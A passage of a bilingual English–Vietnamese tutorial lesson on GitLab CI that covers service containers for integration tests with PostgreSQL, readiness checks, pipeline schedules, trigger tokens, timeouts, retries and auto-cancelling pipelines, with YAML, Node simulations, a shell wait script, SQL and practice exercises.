<p><strong>D. Cancel.</strong> Enable "Auto-cancel redundant pipelines". Temporarily add <code>- sleep 120</code> to the script of <code>test</code>, commit and push; wait until the job is running, then push one more commit.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab) — on your machine you should see:</strong> the first pipeline becomes canceled and the second runs. <strong>Done when:</strong> exactly that; remove <code>interruptible: true</code> from <code>default</code>, repeat, and the old pipeline runs to the end.</p></div>

<h3>cuongthai.com: which of these are worth it</h3>
<div class="note-ct"><p>Today cuongthai.com deploys through a hand-run script; a job that cleans the VPS disk runs weekly on GitHub Actions cron. On GitLab: the clean-up becomes a pipeline schedule; <code>services:</code> is worth adding once a test needs a real PostgreSQL; auto-cancel is cheap enough to enable. A trigger token is not needed yet: one person, one repository, one VPS, no other system to press the button. Periodic work <strong>inside the application</strong> (equipment-loan reminders) does not belong to CI either; that is a <a href="/courses/background-jobs/learn?lessonSlug=job-4-2-lap-lich">repeatable backend job</a>.</p></div>

<h3>How companies do it</h3>
<ul>
<li>Integration tests use a throwaway database with the image version pinned to production's; real migrations run before tests.</li>
<li>Important schedules are owned by an account the team manages, recorded in the runbook (operations handbook), with an alert when no result arrives on time.</li>
<li>Each calling system has its own token, reviewed regularly and revoked when unused.</li>
<li><code>timeout</code> and <code>interruptible</code> live in shared templates (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>); deploy jobs have a <code>resource_group</code> and manual approval (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>).</li>
<li>Typical intern tasks: "tests fail only sometimes" (often a missing database wait), "add a timeout to the hung job", "why did the nightly schedule not run".</li>
</ul>

<h3>Interviewers will ask</h3>
<ul>
<li><strong>Intern/fresher — "A test needs PostgreSQL. What do you do in GitLab CI?"</strong> Model answer: declare <code>services</code> with a pinned image, connect by host name or alias, wait until ready, run migrations and tests. Follow-up: "Why wait if the runner already does?" (it only checks the port). Common mistake: connecting to <code>localhost</code>.</li>
<li><strong>Intern/fresher — "The nightly schedule did not run. What do you check?"</strong> Model answer: is it Active, is the owner still on the project, the time zone, whether <code>workflow:rules</code> filters out <code>schedule</code>. Follow-up: "Why no red alert?" (no pipeline, nothing to be red). Common mistake: only reading job logs.</li>
<li><strong>1–2 years — "Cancel old pipelines without cutting a deploy?"</strong> Model answer: tests <code>interruptible: true</code>, deploy <code>false</code>, choose <code>on_new_commit</code>, add <code>resource_group</code>. Follow-up: "conservative versus interruptible?" Common mistake: assuming jobs are interruptible by default.</li>
<li><strong>3+ years — "Design how another system may start a deploy."</strong> Model answer: narrowest permission (trigger token, or job token with an allowlist), protected branch, environment with approval, a record of who called, revocable, safe if called twice. Follow-up: "What about duplicate calls?" Common mistake: handing one person's <code>api</code> access token to another machine.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>03-cho-db.mjs</code>. Change <code>4</code> to <code>2</code> in the first scenario of the loop, predict the output, run it.</li>
<li>Append the line <code>- { ten: thu sau, cron: '3 23 * * 5', mui: 7 }</code> to <code>lich.yml</code>, predict the UTC time and the tick, then run <code>04-lich.mjs</code>.</li>
<li>In <code>labflow.gitlab-ci.yml</code> change <code>deploy-thu</code>'s <code>interruptible: false</code> to <code>true</code>, predict the second (deploying) line under <code>conservative</code>, run <code>06-huy.mjs</code>, then change it back.</li>
<li>Do part A of "Step by step on your GitLab".</li>
</ol><p><strong>Done when:</strong> step 1 reports ready on attempt 2; step 2 prints "T6 16:03 UTC" and "T6 23:05"; step 3 prints <code>huỷ [deploy-thu]</code> on that line (exactly what you do not want); step 4 shows <code>test-tich-hop</code> green.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">service container</span><span class="v">A side container next to the job, such as a database, gone when the job ends.</span></div>
<div class="kv"><span class="k">alias</span><span class="v">An extra host name the job can use for a service.</span></div>
<div class="kv"><span class="k">integration test</span><span class="v">Testing code together with a real service.</span></div>
<div class="kv"><span class="k">pipeline schedule</span><span class="v">A cron defined in GitLab, run with the owner's permissions.</span></div>
<div class="kv"><span class="k">trigger token</span><span class="v">A secret that lets another system create pipelines over HTTP.</span></div>
<div class="kv"><span class="k">retry / timeout</span><span class="v">Number of reruns and maximum job duration.</span></div>
<div class="kv"><span class="k">interruptible</span><span class="v">The job may be cancelled when a newer commit arrives.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li><code>services:</code> gives a job its own database, reached by host name or alias; the shell executor does not support it.</li>
<li>The runner checks only the port; the job waits for readiness itself with a bounded loop.</li>
<li>Schedules live under Pipeline schedules, run as their owner, in the chosen time zone, and can stop silently.</li>
<li>A trigger token is a real secret: creating a pipeline may mean deploying.</li>
<li><code>timeout</code> stops hung jobs holding a runner; <code>retry</code> is for infrastructure failures only.</li>
<li>Cancelling old pipelines needs the project setting and <code>interruptible: true</code>; deploys stay uninterruptible.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/services/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">GitLab — Services</span><span class="lc-sub">Host name rules, variables passed to services, how the runner waits, service logs.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/schedules/" target="_blank" rel="noopener">
  <span class="lc-ico">⏰</span>
  <span class="lc-body"><span class="lc-title">GitLab — Scheduled pipelines</span><span class="lc-sub">Schedule owner, permissions, inactive schedules and taking ownership.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/triggers/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — Trigger pipelines with the API</span><span class="lc-sub">Creating, using and revoking trigger tokens; webhooks and TRIGGER_PAYLOAD.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax</span><span class="lc-sub">Reference for retry, timeout, interruptible, workflow:auto_cancel, resource_group.</span></span>
</a>
<a class="link-card" href="https://about.gitlab.com/blog/2017/02/10/postmortem-of-database-outage-of-january-31/" target="_blank" rel="noopener">
  <span class="lc-ico">🧯</span>
  <span class="lc-body"><span class="lc-title">GitLab — Postmortem, 31 January 2017</span><span class="lc-sub">Why background work that is "surely running" needs real checking.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 7 · Bài 7.5 · service, lịch, trigger, huỷ và chạy lại</span>
<h2>Một pipeline tốt không chỉ chạy khi bạn push: nó tự dựng CSDL để test, tự chạy theo giờ, nhận lệnh từ hệ thống khác và biết lúc nào phải dừng</h2>
<p class="lead">Bài này trả lời bốn câu: cho job một PostgreSQL tạm thế nào, hẹn giờ pipeline ra sao, hệ thống khác bấm chạy pipeline bằng cách nào, và khi nào huỷ hoặc chạy lại một job. Học xong bạn viết được một <code>.gitlab-ci.yml</code> có test tích hợp, job đêm và luật huỷ pipeline cũ mà không cắt ngang deploy.</p>
<p>Tình huống tuần đầu thực tập: sáng thứ Hai, anh chị trong đội hỏi "báo cáo test đêm đâu, ba hôm nay không thấy?". Không có dòng đỏ nào cả, vì pipeline đêm <strong>không hề chạy</strong>. Người tạo lịch đã rời dự án. Bài này giúp bạn biết phải nhìn vào đâu.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — service container</a>: <code>services:</code> là container phụ sống cùng job, và thiếu kiểm tra sẵn sàng thì test chập chờn. <a href="/courses/github-actions/learn?lessonSlug=ga-1-3-lich-cron">1.3 — schedule</a>: lịch không chạy đúng từng giây. <a href="/courses/github-actions/learn?lessonSlug=ga-7-2-concurrency">7.2 — concurrency</a>: huỷ lượt cũ hợp với test, không hợp với deploy. Bài này chỉ dạy chỗ GitLab làm khác.</p></div>

<p><strong>Cần có sẵn:</strong> thư mục <code>jgc-lab</code> đã cài <code>js-yaml</code>, project <code>labflow</code> và runner executor docker tag <code>jgc-lab</code> từ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>; Node 22 trở lên; bash, curl và jq (công cụ đọc JSON). Windows dùng WSL. Tạo thư mục <code>jgc-lab/b75</code>; mọi tệp của bài nằm cạnh nhau trong đó.</p>

<h3>Liên tưởng: quán ăn thuê bếp theo ca</h3>
<p>Mỗi job là một ca nấu. <strong>Service container</strong> (container dịch vụ đi kèm) là chiếc tủ lạnh thuê riêng cho ca đó, hết ca thì trả. <strong>Pipeline schedule</strong> (pipeline chạy theo lịch) là đồng hồ hẹn giờ gọi ca đêm. <strong>Trigger token</strong> (mã bí mật để gọi pipeline) là số điện thoại riêng: ai biết số thì đặt được món. <strong>timeout</strong> là giờ đóng bếp, <strong>retry</strong> là nấu lại khi bếp mất điện, <strong>interruptible</strong> (cho phép ngắt giữa chừng) là món được bỏ dở khi khách đổi đơn.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">push / merge request</div><div class="lz-nsub">người sửa mã, đã học ở bài 6.4</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">schedule</div><div class="lz-nsub">đồng hồ của GitLab, nguồn là schedule</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">trigger token / API</div><div class="lz-nsub">hệ thống khác gọi, nguồn là trigger hoặc api</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">pipeline</div><div class="lz-nsub">workflow:rules và rules đọc CI_PIPELINE_SOURCE rồi quyết job nào có mặt</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">job trên runner</div><div class="lz-nsub">có thể kèm service, có hạn giờ, có thể bị huỷ hoặc chạy lại</div></div></div>
</div>
<p><code>CI_PIPELINE_SOURCE</code> là biến GitLab tự đặt, cho biết <strong>ai đã tạo ra pipeline</strong>. Hãy nhớ nó, cả bài dựa vào nó.</p>

<h3>Tệp CI của bài</h3>
<p>Lưu thành <code>labflow.gitlab-ci.yml</code> trong <code>b75</code> (khi đưa lên GitLab thì đổi tên thành <code>.gitlab-ci.yml</code>). Đừng cố hiểu hết ngay, các mục dưới giải thích từng khối. Tệp này bỏ luật chạy theo tag của bài 6.4 cho gọn.</p>
<pre><code class="language-yaml">workflow:
  auto_cancel:
    on_new_commit: conservative
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_PIPELINE_SOURCE == "schedule"
    - if: $CI_PIPELINE_SOURCE == "trigger"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH

stages: [test, deploy]

default:
  image: node:22
  tags: [jgc-lab]
  interruptible: true

test:
  stage: test
  timeout: 10 minutes
  retry:
    max: 2
    when: [runner_system_failure, api_failure]
  script:
    - ./ci/test.sh

test-tich-hop:
  stage: test
  image: postgres:17-alpine
  services:
    - name: postgres:17-alpine
      alias: db
  variables:
    POSTGRES_USER: labflow
    POSTGRES_DB: labflow_test
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  timeout: 10 minutes
  script:
    - ./ci/cho-db.sh 30
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

smoke-dem:
  stage: test
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
  script:
    - ./ci/smoke.sh

deploy-thu:
  stage: deploy
  interruptible: false
  resource_group: staging
  timeout: 15 minutes
  rules:
    - if: $CI_PIPELINE_SOURCE != "schedule" &amp;&amp; $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  script:
    - echo "deploy thu $CI_COMMIT_SHORT_SHA"</code></pre>

<h3>services: một PostgreSQL riêng cho mỗi job</h3>
<p><strong>Test tích hợp</strong> (integration test) là test chạy mã cùng với thứ thật bên cạnh nó, ở đây là CSDL. Trong job <code>test-tich-hop</code> có hai container:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Runner tạo service</span><span class="lz-d">Container postgres:17-alpine, đặt thêm tên máy db.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm cổng</span><span class="lz-d">Runner thử mở kết nối TCP tới cổng mà ảnh khai báo (EXPOSE).</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Container của job</span><span class="lz-d">Chạy script, nói chuyện với db:5432 qua mạng nội bộ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Dọn</span><span class="lz-d">Job xong hay hỏng thì service đều dừng. Dữ liệu mất theo.</span></div>
</div>
<p>Ba điểm khác GitHub Actions:</p>
<ul>
<li><strong>Không có khoá <code>ports:</code>.</strong> Job gọi service bằng tên máy, không qua <code>localhost</code> (với executor docker).</li>
<li><strong>Tên máy suy từ tên ảnh:</strong> bỏ phần sau dấu <code>:</code>, đổi dấu <code>/</code> thành <code>__</code> (tên thứ nhất) và <code>-</code> (tên thứ hai). <code>alias</code> (bí danh) cho thêm một tên ngắn, dễ nhớ.</li>
<li><strong>Executor shell không chạy được <code>services:</code>.</strong> Bảng tương thích của GitLab Runner đánh dấu có cho docker và kubernetes, không cho shell.</li>
</ul>
<p>Chạy thử để thấy tên máy. Lưu thành <code>01-dich-vu.mjs</code> rồi gõ <code>node 01-dich-vu.mjs</code> (trong <code>b75</code>):</p>
<pre><code class="language-javascript">// MÔ PHỎNG: job gọi service bằng tên máy nào, service nhận biến nào.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/services');
const ci = yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));

function tenMay(s) {
  const { name, alias } = typeof s === 'string' ? { name: s } : s;
  const goc = name.split(':')[0];                    // bỏ phần sau dấu hai chấm
  const mac = [...new Set([goc.replaceAll('/', '__'), goc.replaceAll('/', '-')])];
  return alias ? [...mac, ...alias.split(/[ ,]+/)] : mac;
}

for (const [ten, job] of Object.entries(ci)) {
  if (!job?.services) continue;
  console.log(&#96;job &#36;{ten}&#96;);
  for (const s of job.services) console.log(&#96;  &#36;{s.name ?? s} -&gt; tên máy: &#36;{tenMay(s).join(', ')}&#96;);
  console.log(&#96;  biến YAML cũng vào service: &#36;{Object.keys(job.variables).join(', ')}&#96;);
}

console.log('--- thử thêm với ảnh có dấu / trong tên');
for (const s of ['postgres:17-alpine', 'nhom/postgres-gis:17', { name: 'redis:7-alpine', alias: 'cache' }]) {
  console.log(&#96;&#36;{s.name ?? s} -&gt; &#36;{tenMay(s).join(', ')}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/services
job test-tich-hop
  postgres:17-alpine -&gt; tên máy: postgres, db
  biến YAML cũng vào service: POSTGRES_USER, POSTGRES_DB, POSTGRES_HOST_AUTH_METHOD, DATABASE_URL
--- thử thêm với ảnh có dấu / trong tên
postgres:17-alpine -&gt; postgres
nhom/postgres-gis:17 -&gt; nhom__postgres-gis, nhom-postgres-gis
redis:7-alpine -&gt; redis, cache</div>
<p>Mô phỏng này chỉ áp luật đặt tên. Nó không tạo container, không kéo ảnh, không xử lý tên có cổng registry hay digest (mã băm của ảnh).</p>

<h3>Biến nào tới được service</h3>
<p>Biến khai trong <code>variables:</code> của tệp YAML (toàn cục hoặc của job) được đưa cả vào service. Vì vậy <code>POSTGRES_USER</code> và <code>POSTGRES_DB</code> ở job là đủ để ảnh postgres tự tạo người dùng và CSDL. Ngược lại, <strong>biến đặt ở Settings → CI/CD → Variables không được đưa vào service</strong>. Muốn dùng, bạn chép qua YAML: <code>POSTGRES_PASSWORD: $MAT_KHAU_TEST</code> (tên biến do bạn đặt, xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>).</p>
<p><code>POSTGRES_HOST_AUTH_METHOD: trust</code> nghĩa là CSDL không hỏi mật khẩu. Chỉ chấp nhận được vì CSDL này trống, sống vài phút và dành riêng cho job. <strong>Đừng bao giờ</strong> đặt như thế cho CSDL thật. Và đừng trỏ <code>DATABASE_URL</code> của test vào CSDL thật: ngày 10/10/2026, chạy test ở máy cá nhân với khoá lưu trữ thật đã để rác test lại trên bucket production của cuongthai.com. Với CSDL, hậu quả còn nặng hơn.</p>

<h3>"Cổng đã mở" chưa phải "CSDL đã sẵn sàng"</h3>
<p>Runner chỉ kiểm cổng TCP, không hỏi CSDL đã trả lời được câu lệnh chưa. Theo tài liệu cấu hình runner, nó chờ tối đa <code>wait_for_services_timeout</code> giây (mặc định 30). Không chờ được thì log có cảnh báo <code>Service … probably didn't start properly</code>; đừng trông vào dòng đó để chặn test. Thấy sự khác nhau bằng một máy chủ giả mở cổng ngay nhưng 1,5 giây sau mới sẵn sàng. Lưu thành <code>02-cong-mo.mjs</code>:</p>
<pre><code class="language-javascript">// "Cổng đã mở" chưa phải "CSDL đã sẵn sàng". Máy chủ giả, KHÔNG phải PostgreSQL.
import net from 'node:net';

const CONG = 20400;
const bat = Date.now();
const may = net.createServer((s) =&gt; {
  s.on('error', () =&gt; {});
  s.once('data', () =&gt; s.end(Date.now() - bat &lt; 1500 ? 'dang khoi dong' : 'san sang'));
});
await new Promise((r) =&gt; may.listen(CONG, '127.0.0.1', r));

// kiểu 1: chỉ mở kết nối TCP rồi đóng
const congMo = () =&gt; new Promise((r) =&gt; {
  const s = net.connect(CONG, '127.0.0.1', () =&gt; { s.end(); r(true); });
  s.on('error', () =&gt; r(false));
});
// kiểu 2: hỏi hẳn một câu và đọc câu trả lời
const hoi = () =&gt; new Promise((r, hong) =&gt; {
  const s = net.connect(CONG, '127.0.0.1', () =&gt; s.write('SELECT 1'));
  s.once('data', (d) =&gt; { s.end(); r(String(d)); });
  s.on('error', hong);
});

try {
  console.log(&#96;kiểm cổng TCP : &#36;{(await congMo()) ? 'mở' : 'đóng'}&#96;);
  console.log(&#96;test chạy ngay: &#36;{await hoi()}&#96;);
  let lan = 1;
  while ((await hoi()) !== 'san sang') { lan++; await new Promise((r) =&gt; setTimeout(r, 500)); }
  console.log(&#96;chờ đúng cách : san sang ở lần hỏi thứ &#36;{lan}&#96;);
} finally {
  may.close();
}</code></pre>
<div class="out">kiểm cổng TCP : mở
test chạy ngay: dang khoi dong
chờ đúng cách : san sang ở lần hỏi thứ 4</div>
<p>Số lần hỏi là của một lần chạy trên máy soạn (macOS arm64, Node 26.8.1); máy bạn có thể khác. Cách chữa là để chính job hỏi CSDL tới khi nó trả lời, <strong>có giới hạn số lần</strong>. Lưu thành <code>cho-db.sh</code>:</p>
<pre><code class="language-bash">#!/bin/sh
# Dùng: ci/cho-db.sh [số-lần-thử]. Cần biến DATABASE_URL.
set -eu
: "&#36;{DATABASE_URL:?thiếu DATABASE_URL}"
han="&#36;{1:-30}"
lan=1
until pg_isready -d "$DATABASE_URL" -q; do
  if [ "$lan" -ge "$han" ]; then
    echo "CSDL chưa sẵn sàng sau $han lần thử" &gt;&amp;2
    exit 1
  fi
  lan=$((lan + 1))
  sleep 1
done
echo "CSDL sẵn sàng ở lần thử thứ $lan"</code></pre>
<p><code>pg_isready</code> là công cụ đi kèm PostgreSQL, trả mã 0 khi máy chủ nhận kết nối. Máy bạn chưa cần PostgreSQL để thử script: <code>03-cho-db.mjs</code> đặt một <code>pg_isready</code> giả lên đầu <code>PATH</code> rồi chạy đúng tệp trên.</p>
<pre><code class="language-javascript">// Chạy THẬT cho-db.sh, nhưng thay pg_isready bằng bản giả (máy này không cần PostgreSQL).
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';

const kich = fileURLToPath(new URL('cho-db.sh', import.meta.url));
const tam = fs.mkdtempSync(path.join(os.tmpdir(), 'b75-'));
// bản giả: trả mã 2 ("không trả lời") cho tới lần gọi thứ SAN_SANG
fs.writeFileSync(path.join(tam, 'pg_isready'), &#96;#!/bin/sh
n=$(($(cat "$DEM" 2&gt;/dev/null || echo 0) + 1))
echo "$n" &gt; "$DEM"
[ "$n" -ge "$SAN_SANG" ] || exit 2
&#96;, { mode: 0o755 });

try {
  for (const [tieuDe, sanSang, han] of [['CSDL lên sau vài giây', 4, 30], ['CSDL không bao giờ lên', 999, 3]]) {
    console.log(&#96;--- &#36;{tieuDe}&#96;);
    const r = spawnSync('sh', [kich, String(han)], {
      encoding: 'utf8', timeout: 15000,
      env: {
        PATH: &#96;&#36;{tam}:&#36;{process.env.PATH}&#96;, SAN_SANG: String(sanSang),
        DEM: path.join(tam, &#96;dem-&#36;{sanSang}&#96;), DATABASE_URL: 'postgresql://labflow@db:5432/labflow_test',
      },
    });
    process.stdout.write(r.stdout + r.stderr);
    console.log(&#96;mã thoát: &#36;{r.status}&#96;);
  }
} finally {
  fs.rmSync(tam, { recursive: true, force: true });
}</code></pre>
<div class="out">--- CSDL lên sau vài giây
CSDL sẵn sàng ở lần thử thứ 4
mã thoát: 0
--- CSDL không bao giờ lên
CSDL chưa sẵn sàng sau 3 lần thử
mã thoát: 1</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — thay vòng chờ bằng <code>sleep 10</code>.</strong> Máy nhanh thì phí thời gian, máy bận thì 10 giây vẫn thiếu, và test đỏ ngẫu nhiên. Vòng chờ có giới hạn thì đi ngay khi sẵn sàng, và khi hỏng thật thì nói rõ lý do. Nếu ảnh service mở nhiều cổng, biến <code>HEALTHCHECK_TCP_PORT</code> (khai trong <code>variables</code> của service) chỉ cho runner cổng cần kiểm.</p></div>

<h3>Test tích hợp bắt được gì mà unit test bỏ lọt</h3>
<p>Hàm <code>trungLich</code> của LabFlow chặn đặt phòng trùng ở tầng mã. Nhưng hai request đến cùng lúc đều có thể thấy "chưa ai đặt". Ràng buộc <code>EXCLUDE</code> (loại trừ: không cho hai dòng "đụng nhau") của PostgreSQL chặn ở tầng CSDL. Chỉ CSDL thật mới kiểm được nó. Lưu thành <code>tich-hop.sql</code>:</p>
<pre><code class="language-sql">CREATE EXTENSION IF NOT EXISTS btree_gist;

CREATE TABLE lich (
  id    serial PRIMARY KEY,
  phong text NOT NULL,
  tu    int  NOT NULL,
  den   int  NOT NULL CHECK (den &gt; tu),
  EXCLUDE USING gist (phong WITH =, int4range(tu, den) WITH &amp;&amp;)
);

-- nối đuôi nhau (7-9 rồi 9-11): phải nhận
INSERT INTO lich (phong, tu, den) VALUES ('A1', 7, 9), ('A1', 9, 11);

-- chồng giờ (8-10): CSDL phải chặn
DO $$
BEGIN
  INSERT INTO lich (phong, tu, den) VALUES ('A1', 8, 10);
  RAISE EXCEPTION 'CSDL đã cho đặt trùng';
EXCEPTION WHEN exclusion_violation THEN
  RAISE NOTICE 'OK: CSDL chặn lịch trùng';
END
$$;</code></pre>
<p>Đọc tệp này theo bốn ý:</p>
<ul>
<li><code>EXCLUDE USING gist (phong WITH =, int4range(tu, den) WITH &amp;&amp;)</code> nghĩa là: nếu dòng mới <strong>cùng phòng</strong> (<code>=</code>) <strong>VÀ</strong> khoảng giờ <strong>chồng</strong> (<code>&amp;&amp;</code>) với một dòng đã có thì từ chối. Khác phòng, hoặc không chồng giờ, thì nhận.</li>
<li><code>int4range(tu, den)</code> ghép hai số nguyên thành một khoảng, gồm đầu và không gồm cuối. <code>int4range(7, 9)</code> không gồm 9, nên lịch 9–11 được nhận; lịch 8–10 chồng vào nên bị chặn.</li>
<li><code>USING gist</code> chọn loại chỉ mục GiST, loại hiểu được phép "chồng nhau". Phần mở rộng <code>btree_gist</code> cho phép dùng thêm <code>=</code> trên cột <code>phong</code> trong cùng chỉ mục đó.</li>
<li>Khối <code>DO $$ … $$</code> là một đoạn lệnh chạy một lần. Nó cố chèn lịch trùng. Bị chặn thì nhảy xuống <code>EXCEPTION WHEN exclusion_violation</code> và in "OK": <strong>đạt</strong>. Chèn được thì dòng <code>RAISE EXCEPTION</code> ngay sau làm <code>psql</code> báo lỗi: <strong>trượt</strong>.</li>
</ul>
<p>Chép <code>cho-db.sh</code> và <code>tich-hop.sql</code> vào <code>labflow/ci/</code>. Trước khi đẩy lên, thử ngay trên máy bạn:</p>
<pre><code class="language-bash">docker run -d --rm --name lf-db -e POSTGRES_USER=labflow -e POSTGRES_DB=labflow_test &#92;
  -e POSTGRES_HOST_AUTH_METHOD=trust postgres:17-alpine
until docker exec lf-db pg_isready -h 127.0.0.1 -U labflow -d labflow_test; do sleep 1; done
docker cp tich-hop.sql lf-db:/tmp/tich-hop.sql
docker exec lf-db psql -U labflow -d labflow_test -v ON_ERROR_STOP=1 -f /tmp/tich-hop.sql
docker stop lf-db</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker/PostgreSQL) — trên máy bạn, cần thấy:</strong> vòng <code>until</code> kết thúc khi CSDL nhận kết nối; lệnh <code>psql</code> tạo bảng, chèn hai lịch nối đuôi, rồi in một dòng NOTICE "OK: CSDL chặn lịch trùng". <strong>Đạt khi:</strong> <code>psql</code> thoát mã 0. Xoá dòng <code>EXCLUDE</code> (và dấu phẩy trước nó) rồi làm lại thì <code>psql</code> phải báo lỗi "CSDL đã cho đặt trùng".</p></div>
<p>Khi service hỏng khó hiểu, đặt tạm <code>CI_DEBUG_SERVICES: "true"</code> để log của service hiện trong log job. Tài liệu cảnh báo nó có thể làm lộ cả biến đã che, nên tắt ngay sau khi soi. Muốn hai service gọi được nhau thì bật cờ <code>FF_NETWORK_PER_BUILD</code>.</p>

<h3>Pipeline schedule: cron nằm trong GitLab, không nằm trên máy bạn</h3>
<p><strong>cron</strong> là cách viết lịch bằng năm ô: phút, giờ, ngày trong tháng, tháng, thứ. <code>0 2 * * *</code> là 02:00 mỗi ngày. Trong GitLab, lịch <strong>không viết trong YAML</strong>. Bạn tạo ở <em>Build → Pipeline schedules → New schedule</em>: mô tả, mẫu cron, múi giờ, nhánh hoặc tag đích, biến (nếu cần), ô kích hoạt. Qua API, trường múi giờ tên là <code>cron_timezone</code> và mặc định là UTC.</p>
<table><thead><tr><th>Điều cần nhớ</th><th>Hệ quả</th></tr></thead><tbody>
<tr><td>Pipeline chạy bằng <strong>quyền của chủ lịch</strong> (schedule owner)</td><td>Chủ lịch bị khoá hoặc bị gỡ khỏi project thì lịch có thể thành Inactive. Maintainer hoặc Owner bấm "Take ownership" để nhận lại.</td></tr>
<tr><td>Muốn đặt lịch trên nhánh bảo vệ phải có quyền merge vào nhánh đó</td><td>Nếu <code>main</code> chỉ cho Maintainer merge thì intern vai trò Developer không tạo được lịch trên đó.</td></tr>
<tr><td>Bộ lập lịch của GitLab chạy theo nhịp riêng (GitLab.com: <code>*/5 * * * *</code>)</td><td>Lịch không chạy dày hơn nhịp đó, và giờ thực có thể trễ hơn phút bạn ghi.</td></tr>
<tr><td>GitLab.com gói Free: tối đa 10 lịch mỗi project, 24 pipeline mỗi ngày cho một lịch</td><td>Lịch dày hơn bị giãn ra. Gói trả phí và bản tự cài có số khác.</td></tr>
<tr><td>Nút ▶ chạy lịch ngay, tối đa một lần mỗi phút</td><td>Chạy tay dùng quyền của <strong>bạn</strong>, không phải của chủ lịch. Xanh khi bấm tay chưa chắc xanh khi tự chạy.</td></tr>
</tbody></table>
<p>Ba lịch thử cho LabFlow, lưu thành <code>lich.yml</code> (<code>mui</code> là số giờ lệch so với UTC; đây là tệp cho mô phỏng, GitLab không đọc nó):</p>
<pre><code class="language-yaml"># Ba lịch thử cho LabFlow
- { ten: smoke đêm, cron: '0 2 * * *', mui: 7 }
- { ten: kiểm đầu giờ làm, cron: '7 8 * * 1-5', mui: 7 }
- { ten: kiểm liên tục, cron: '*/30 * * * *', mui: 7 }</code></pre>
<p>Lưu chương trình thành <code>04-lich.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG pipeline schedule: cron + múi giờ + nhịp của bộ lập lịch + trần mỗi ngày.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — số liệu theo docs.gitlab.com/user/gitlab_com');
const NHIP = 5;      // GitLab.com: bộ lập lịch chạy theo */5
const TRAN = 24;     // gói Free: số pipeline mỗi ngày của MỘT lịch

const khop = (o, v) =&gt; o.split(',').some((m) =&gt; {
  const [dai, buoc = '1'] = m.split('/');
  if (dai === '*') return v % Number(buoc) === 0;   // đủ cho ô phút và giờ (bắt đầu từ 0)
  const [a, b = a] = dai.split('-').map(Number);
  return v &gt;= a &amp;&amp; v &lt;= b &amp;&amp; (v - a) % Number(buoc) === 0;
});
const hai = (n) =&gt; String(n).padStart(2, '0');
const THU = ['CN', 'T2', 'T3', 'T4', 'T5', 'T6', 'T7'];
const ghi = (d) =&gt; &#96;&#36;{THU[d.getUTCDay()]} &#36;{hai(d.getUTCHours())}:&#36;{hai(d.getUTCMinutes())}&#96;;

for (const l of yaml.load(fs.readFileSync(new URL('lich.yml', import.meta.url), 'utf8'))) {
  const [phut, gio, , , thu] = l.cron.split(' ');     // bài này chỉ dùng ô ngày, tháng là *
  const khopLich = [];
  // t là "giờ đồng hồ" theo múi của lịch, bắt đầu 00:00 thứ Hai 07/12/2026
  for (let i = 0; i &lt; 7 * 24 * 60; i++) {
    const t = new Date(Date.UTC(2026, 11, 7, 0, i));
